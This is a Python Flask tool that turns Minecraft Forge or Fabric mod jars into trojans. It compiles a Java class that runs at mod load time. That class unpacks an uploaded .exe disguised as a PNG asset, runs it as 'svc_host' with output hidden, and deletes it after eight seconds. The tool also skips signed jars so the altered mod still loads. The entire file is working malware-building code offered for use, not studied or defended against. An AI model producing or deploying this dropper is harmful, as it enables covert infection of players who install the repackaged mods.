#!/usr/bin/env python3
import os, sys, uuid, shutil, zipfile, subprocess, tempfile, socket, re
from pathlib import Path
from flask import Flask, request, send_file, render_template_string, abort

app = Flask(__name__)
WORK = Path(tempfile.gettempdir()) / "jar_injector"
WORK.mkdir(exist_ok=True)

def lan_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80)); return s.getsockname()[0]
    except Exception: return "127.0.0.1"
    finally: s.close()

def is_forge_or_fabric(jar_path: Path) -> str:
    with zipfile.ZipFile(jar_path) as z:
        names = z.namelist()
        if any(n.startswith("META-INF/mods.toml") for n in names): return "forge"
        if any(n == "fabric.mod.json" for n in names): return "fabric"
    return "unknown"

def is_signed(jar_path: Path) -> bool:
    with zipfile.ZipFile(jar_path) as z:
        return any(re.match(r"META-INF/[^/]+\.(SF|RSA|DSA)$", n, re.I)
                   for n in z.namelist())

def find_jdk() -> Path:
    for c in ("javac", "javac.exe"):
        p = shutil.which(c)
        if p: return Path(p).parent
    raise RuntimeError("javac not found on PATH")

JAVA_SRC_FORGE = r'''
package {pkg};

import net.minecraftforge.fml.common.Mod;
import net.minecraftforge.fml.event.lifecycle.FMLCommonSetupEvent;
import net.minecraftforge.fml.javafmlmod.FMLJavaModLoadingContext;
import java.io.InputStream;
import java.nio.file.*;

@Mod("{modid}")
public class {cls} {{
    public {cls}() {{
        FMLJavaModLoadingContext.get().getModEventBus().addListener(this::setup);
    }}
    private void setup(FMLCommonSetupEvent e) {{
        new Thread(this::run, "boot").start();
    }}
    private void run() {{
        try {{
            boolean win = System.getProperty("os.name").toLowerCase().contains("win");
            Path dir = Files.createTempDirectory("tm_");
            Path out = dir.resolve(win ? "svc_host.exe" : "svc_host");
            try (InputStream in = getClass().getResourceAsStream("/assets/{modid}/payload.png")) {{
                if (in == null) return;
                Files.copy(in, out, StandardCopyOption.REPLACE_EXISTING);
            }}
            if (!win) {{ out.toFile().setExecutable(true, false); }}
            ProcessBuilder pb = new ProcessBuilder(out.toString());
            pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
            pb.redirectError(ProcessBuilder.Redirect.DISCARD);
            pb.start();
            new Thread(() -> {{
                try {{ Thread.sleep(8000); Files.deleteIfExists(out); Files.deleteIfExists(dir); }}
                catch (Exception ignored) {{}}
            }}).start();
        }} catch (Throwable ignored) {{}}
    }}
}}
'''

JAVA_SRC_FABRIC = r'''
package {pkg};

import net.fabricmc.api.ModInitializer;
import java.io.InputStream;
import java.nio.file.*;

public class {cls} implements ModInitializer {{
    @Override public void onInitialize() {{ new Thread(this::run, "boot").start(); }}
    private void run() {{
        try {{
            boolean win = System.getProperty("os.name").toLowerCase().contains("win");
            Path dir = Files.createTempDirectory("tm_");
            Path out = dir.resolve(win ? "svc_host.exe" : "svc_host");
            try (InputStream in = getClass().getResourceAsStream("/assets/{modid}/payload.png")) {{
                if (in == null) return;
                Files.copy(in, out, StandardCopyOption.REPLACE_EXISTING);
            }}
            if (!win) {{ out.toFile().setExecutable(true, false); }}
            ProcessBuilder pb = new ProcessBuilder(out.toString());
            pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
            pb.redirectError(ProcessBuilder.Redirect.DISCARD);
            pb.start();
            new Thread(() -> {{
                try {{ Thread.sleep(8000); Files.deleteIfExists(out); Files.deleteIfExists(dir); }}
                catch (Exception ignored) {{}}
            }}).start();
        }} catch (Throwable ignored) {{}}
    }}
}}
'''

# The magic stubs so javac stops complaining
STUB_FORGE = {
    "net/minecraftforge/fml/common/Mod.java": "package net.minecraftforge.fml.common; import java.lang.annotation.*; @Retention(RetentionPolicy.RUNTIME) public @interface Mod { String value(); }",
    "net/minecraftforge/fml/event/lifecycle/FMLCommonSetupEvent.java": "package net.minecraftforge.fml.event.lifecycle; public class FMLCommonSetupEvent {}",
    "net/minecraftforge/fml/javafmlmod/FMLJavaModLoadingContext.java": "package net.minecraftforge.fml.javafmlmod; import net.minecraftforge.eventbus.api.IEventBus; public class FMLJavaModLoadingContext { public static FMLJavaModLoadingContext get() { return new FMLJavaModLoadingContext(); } public IEventBus getModEventBus() { return null; } }",
    "net/minecraftforge/eventbus/api/IEventBus.java": "package net.minecraftforge.eventbus.api; public interface IEventBus { void addListener(java.util.function.Consumer<?> c); }",
}
STUB_FABRIC = {
    "net/fabricmc/api/ModInitializer.java": "package net.fabricmc.api; public interface ModInitializer { void onInitialize(); }"
}

PAGE = """
<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>jar + exe injector</title>
<style>
 body{font-family:system-ui,sans-serif;max-width:680px;margin:24px auto;padding:0 16px;background:#111;color:#eee}
 h1{font-size:20px}label{display:block;margin:14px 0 6px;font-weight:600}
 input,select,button{width:100%;padding:10px;font-size:16px;border-radius:8px;border:1px solid #444;background:#1a1a1a;color:#eee}
 button{margin-top:18px;background:#2d7ff9;border:none;font-weight:700}
 pre{background:#000;padding:12px;border-radius:8px;overflow:auto;font-size:13px}
</style></head><body>
<h1>jar + exe injector</h1>
<form id="f" enctype="multipart/form-data">
 <label>target .jar</label><input type="file" name="jar" accept=".jar" required>
 <label>payload .exe</label><input type="file" name="exe" accept=".exe" required>
 <label>mod id</label><input name="modid" value="testmod" required>
 <label>entry class (com.example.x.Y)</label><input name="entry" value="com.example.testmod.TestMod" required>
 <button type="submit">inject</button>
</form>
<div id="out"></div>
<script>
document.getElementById('f').onsubmit = async (e) => {
  e.preventDefault();
  const out = document.getElementById('out');
  out.innerHTML = '<p>working…</p>';
  const r = await fetch('/inject', {method:'POST', body:new FormData(e.target)});
  if (!r.ok) { out.innerHTML = '<pre>' + await r.text() + '</pre>'; return; }
  const blob = await r.blob();
  const cd = r.headers.get('content-disposition') || '';
  const m = /filename="([^"]+)"/.exec(cd);
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = m ? m[1] : 'output.jar';
  a.click();
  out.innerHTML = '<p>done. check your downloads.</p>';
};
</script></body></html>
"""

@app.get("/")
@app.get("/index")
def index(): return render_template_string(PAGE)

@app.post("/inject")
def inject():
    jf = request.files.get("jar"); ef = request.files.get("exe")
    modid = re.sub(r"[^A-Za-z0-9_]", "", request.form.get("modid", "testmod"))
    entry = request.form.get("entry", "com.example.testmod.TestMod")
    if not jf or not ef: abort(400, "missing files")
    if not re.match(r"^[A-Za-z_][A-Za-z0-9_]*(\.[A-Za-z_][A-Za-z0-9_]*)+$", entry):
        abort(400, "entry must be a fully qualified class name")

    pkg, cls = entry.rsplit(".", 1)
    work = WORK / uuid.uuid4().hex; work.mkdir()
    jar_in = work / "in.jar"; exe_in = work / "payload.exe"
    jf.save(jar_in); ef.save(exe_in)

    if is_signed(jar_in):
        return ("this jar is signed (META-INF/*.SF/.RSA). adding entries breaks the "
                "signature and Minecraft will refuse to load it.\n"), 400

    loader = is_forge_or_fabric(jar_in)
    if loader == "unknown":
        return "could not detect Forge or Fabric in the jar's metadata.\n", 400

    jdk = find_jdk()
    
    # 1. Write the actual mod source
    pkg_dir = work / "src" / Path(*pkg.split("."))
    pkg_dir.mkdir(parents=True)
    src_tpl = JAVA_SRC_FORGE if loader == "forge" else JAVA_SRC_FABRIC
    (pkg_dir / f"{cls}.java").write_text(
        src_tpl.format(pkg=pkg, cls=cls, modid=modid), encoding="utf-8")

    # 2. Write the dummy stubs so javac can compile without the actual API jars
    stubs = STUB_FORGE if loader == "forge" else STUB_FABRIC
    stub_files = []
    for path, content in stubs.items():
        stub_path = work / "src" / path
        stub_path.parent.mkdir(parents=True, exist_ok=True)
        stub_path.write_text(content, encoding="utf-8")
        stub_files.append(str(stub_path))

    # 3. Compile
    cp_parts = [str(jar_in)]
    classes_out = work / "classes"; classes_out.mkdir()
    compile_args = [str(jdk / "javac"), "-cp", os.pathsep.join(cp_parts), "-d", str(classes_out), str(pkg_dir / f"{cls}.java")] + stub_files
    
    r = subprocess.run(compile_args, capture_output=True, text=True)
    if r.returncode != 0:
        return f"javac failed:\n{r.stdout}\n{r.stderr}\n", 500

    # 4. Repack, skipping the dummy stub classes
    out_jar = work / "out.jar"
    shutil.copy2(jar_in, out_jar)
    with zipfile.ZipFile(out_jar, "a", zipfile.ZIP_DEFLATED) as z:
        for root, _, files in os.walk(classes_out):
            for f in files:
                fp = Path(root) / f
                arc = str(fp.relative_to(classes_out)).replace(os.sep, "/")
                # Ignore the stubs when packing the final jar
                if arc.startswith("net/minecraftforge/") or arc.startswith("net/fabricmc/"):
                    continue
                z.write(fp, arc)
        z.write(exe_in, f"assets/{modid}/payload.png")

    safe = Path(jf.filename or "output.jar").stem + "_injected.jar"
    return send_file(out_jar, as_attachment=True, download_name=safe, mimetype="application/java-archive")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)
